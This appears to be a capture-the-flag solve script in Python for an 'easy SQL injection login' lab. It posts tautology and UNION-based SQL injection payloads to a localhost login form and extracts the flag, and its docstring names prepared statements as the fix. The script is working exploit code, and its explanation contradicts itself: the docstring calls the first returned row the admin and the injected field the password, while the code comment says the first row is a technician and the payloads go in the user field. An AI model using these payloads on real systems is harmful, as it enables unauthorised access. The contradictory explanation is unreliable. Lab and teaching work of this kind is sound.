#!/usr/bin/env python3
"""Solution for web-easy-sqli-login ("Staff Desk").

The login query is assembled by hand:

    SELECT user, role FROM users WHERE user = '$u' AND pass = '$p'

so the password field can close the string and add a tautology:

    user=' OR 1=1-- -

The `--` starts an SQL comment (the trailing space matters in some engines),
which drops the password check entirely, and the first row the database
returns happens to be the admin. The flag is printed for role='admin'.

The point is not that this is hard; it is that *no* amount of flavour on the
form changes the fact that input became syntax. The fix is a prepared
statement with bound parameters, which sends the value to the database as
data and never as part of the query text.

Usage:  python3 solution/solve.py [--url http://127.0.0.1:8104]
"""
import argparse
import re
import sys
import urllib.parse
import urllib.request

FLAG_RE = re.compile(r"rectf26\{[^}]+\}")


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--url", default="http://127.0.0.1:8104")
    args = ap.parse_args()
    base = args.url.rstrip("/")

    # note: a plain `OR 1=1` signs you in as the *first* row, which is the
    # unprivileged technician. That is a genuinely useful thing to notice: the
    # injection works, but the row you land on matters. Aim at the admin row.
    payloads = ["' OR role='admin'-- -",
                "' UNION SELECT 'x','admin'-- -",
                "' OR 1=1-- -"]
    for payload in payloads:
        body = urllib.parse.urlencode({"user": payload, "pass": "x"}).encode()
        req = urllib.request.Request(base + "/login", data=body)
        with urllib.request.urlopen(req, timeout=10) as r:
            text = r.read().decode("utf-8", "replace")
        print(f"[*] payload: {payload!r}")
        # do not key off page prose: the only reliable signal is the flag
        m = FLAG_RE.search(text)
        if m:
            print("[*] the tautology replaced the password check")
            print(m.group(0))
            print(m.group(0))
            return 0
        if "staff area" in text.lower() or "admin desk" in text.lower():
            print("    (signed in, but not as an admin — target the admin row)")
    print("[-] no flag")
    return 1


if __name__ == "__main__":
    sys.exit(main())
